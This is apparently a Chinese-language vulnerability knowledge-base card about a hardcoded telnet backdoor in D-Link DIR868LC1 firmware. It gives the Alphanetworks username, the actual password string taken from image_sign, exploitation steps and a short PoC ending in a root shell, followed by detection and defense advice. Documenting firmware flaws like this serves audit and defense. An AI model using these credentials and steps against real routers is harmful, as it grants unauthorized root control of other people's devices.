---
id: iot-dlink-dir868lc-telnetd-alphanetworks-image-sign
title: D-Link 固件 telnetd 硬编码账号 Alphanetworks：密码取 /etc/config/image_sign，从固件即可推出登录口令
type: scenario
domain: iot
path: iot
technique: firmware-telnetd-hardcoded-alphanetworks-image-sign
aliases:
- Alphanetworks 账号
- image_sign 密码
- D-Link telnet 后门
- S80telnetd.sh
- 硬编码 telnet 凭据
- 路由器厂商调试账号
tags:
- iot
- router
- firmware
- dlink
- telnet
- backdoor
- hardcoded-credentials
- embedded
- root-shell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V848
  verified_at: '2026-11-16T06:40:20+08:00'
  notes: 已对照原文与全部21图核对：图18 grep telnetd 命中 /etc/init.d/S80telnetd.sh（telnetd -l /usr/sbin/login -u Alphanetworks:$image_sign -i br0 & 及 -t 超长超时分支、无参 telnetd、killall 分支），图19 cat etc/config/image_sign 输出 wrgac35_dlink.2013gui_dir868lc，提取路径/型号 DIR868LC1_FW301b08.bin 与卡一致。dedup复核：与 WayOS mqtt_ai 硬编码 telnet 后门（二进制反编译路径）为related非同链；dup-scan无pair。原文仅给分析镜像版本非受影响区间，未填affected_versions。未验证点：原文未实际telnet登录，root权限为按init启动方式的合理推断。
---

## 一句话结论

D-Link DIR868LC1 固件的 `/etc/init.d/S80telnetd.sh` 在启动 telnetd 时通过 `-l /usr/sbin/login -u Alphanetworks:$image_sign` 传入硬编码账号 `Alphanetworks`，密码直接取 `/etc/config/image_sign` 的内容（该固件中为 `wrgac35_dlink.2013gui_dir868lc`）；攻击者解包固件即可得到完整登录凭据，以 root 身份 telnet 登录设备。

## 原理

- **telnetd 的参数化登录**：BusyBox telnetd 的 `-l` 指定登录程序（这里是 `/usr/sbin/login`），`-u user:pass` 提供用户名与口令用于自动登录。启动脚本把厂商调试账号 `Alphanetworks` 与 `$image_sign` 写进这条命令。
- **密码来源公开可读**：`$image_sign` 是脚本从 `/etc/config/image_sign` 读取的镜像签名字符串（该固件为 `wrgac35_dlink.2013gui_dir868lc`），它随固件发布、解包即可查看，等于口令对任何拿到固件的人公开。
- **为什么是 root**：telnetd 由 init 脚本以 root 启动，登录后的 shell 即 root 权限；该账号与 Web 管理口令解耦，用户改 Web 密码不会清除此通道。
- **为什么可复用**：这是「厂商调试后门账号」的典型实现——固定用户名 + 由文件/型号派生的密码 + 启动脚本明文传入；审计任何固件都可用同样的 `grep telnetd` 路径发现。

## 触发条件

- 设备运行包含该脚本与 `image_sign` 文件的固件（原文分析镜像为 D-Link DIR868LC1 的 `DIR868LC1_FW301b08.bin`）。
- 设备的 23/telnet 端口可从攻击者网络访问（LAN 内或端口映射到公网）。
- 设备未在后续固件移除该调试账号或修改 `-u` 参数。

## 利用步骤

1. 获取目标型号固件并解包（binwalk -e、unsquashfs）。
2. 在 rootfs 中检索 telnetd：`grep -r "telnetd" .`，命中 `/etc/init.d/S80telnetd.sh`。
3. 查看脚本中的启动命令，得到硬编码用户名 `Alphanetworks` 与密码变量 `$image_sign`。
4. 读取密码文件：`cat etc/config/image_sign`，得到实际口令字符串。
5. 连接目标 23 端口，在 login 提示下输入 `Alphanetworks` 与上一步的口令，获得 root shell 后执行 `id` 验证。
6. 记录脚本、密码文件与登录过程作为证据；测试后按授权要求恢复现场。

## PoC

```text
# 固件解包后检索
grep -r "telnetd" ./squashfs-root 2>/dev/null
# 命中 ./etc/init.d/S80telnetd.sh：
#   telnetd -l /usr/sbin/login -u Alphanetworks:$image_sign -i br0 &

# 读取硬编码密码来源
cat ./squashfs-root/etc/config/image_sign
# wrgac35_dlink.2013gui_dir868lc   <- telnet 登录密码

# 登录设备
telnet <device-ip>
# login: Alphanetworks
# password: <image_sign 的内容>
```

原文还给出同脚本的另外两条分支：`telnetd -i br0 -t 99999999999999999999999999999 &`（超长超时）与无参 `telnetd &`，说明调试 telnet 在多种配置下都会启动。

## 变体与关联

- 与 [[code-analysis-reverse-firmware-wayos-mqtt-ai-hardcoded-telnet-backdoor]] 的对比：同属固件硬编码 telnet 后门；该卡凭据硬编码在 `mqtt_ai` 二进制中需要反编译还原，本案由启动脚本直接 `-u Alphanetworks:$image_sign` 传入、密码来自 `image_sign` 文件，提取路径与 PoC 明显不同，故独立成卡。
- 变体：其他厂商可能用固定 `-u vendor:password`、固定 `/etc/shadow` 哈希、`dropbear` 的 authorized_keys 或 `login` 程序替换实现同类后门。
- 关联：[[iot-tplink-wr740-httpdebug-backdoor-pty-cmd]]（另一类厂商调试后门，隐藏 URL + 硬编码凭据）。
- 边界：后续固件删除脚本、telnetd 被防火墙阻断或 `image_sign` 被改为秘密值时失效；dlink 部分型号的账号/密码文件可能不同，需按固件核实。

## 检测与防御

- 检测：设备监听 23/telnet 且非业务需要；启动脚本（`/etc/init.d/S*`、rcS、inittab）中出现 `telnetd` 及 `-u`/`-t` 参数；rootfs 中存在 `image_sign` 并被登录命令引用；`/etc/passwd`/`shadow` 中有厂商默认账号。
- 防御：从固件和启动脚本移除调试 telnetd 与厂商账号；仅保留必要的管理服务并限制源地址；升级已修复固件；对固件做启动项与默认凭据基线审计。
- 修复验证：解包新固件确认 `grep -r telnetd` 无命中、23 端口关闭、`image_sign` 不再作为登录口令。
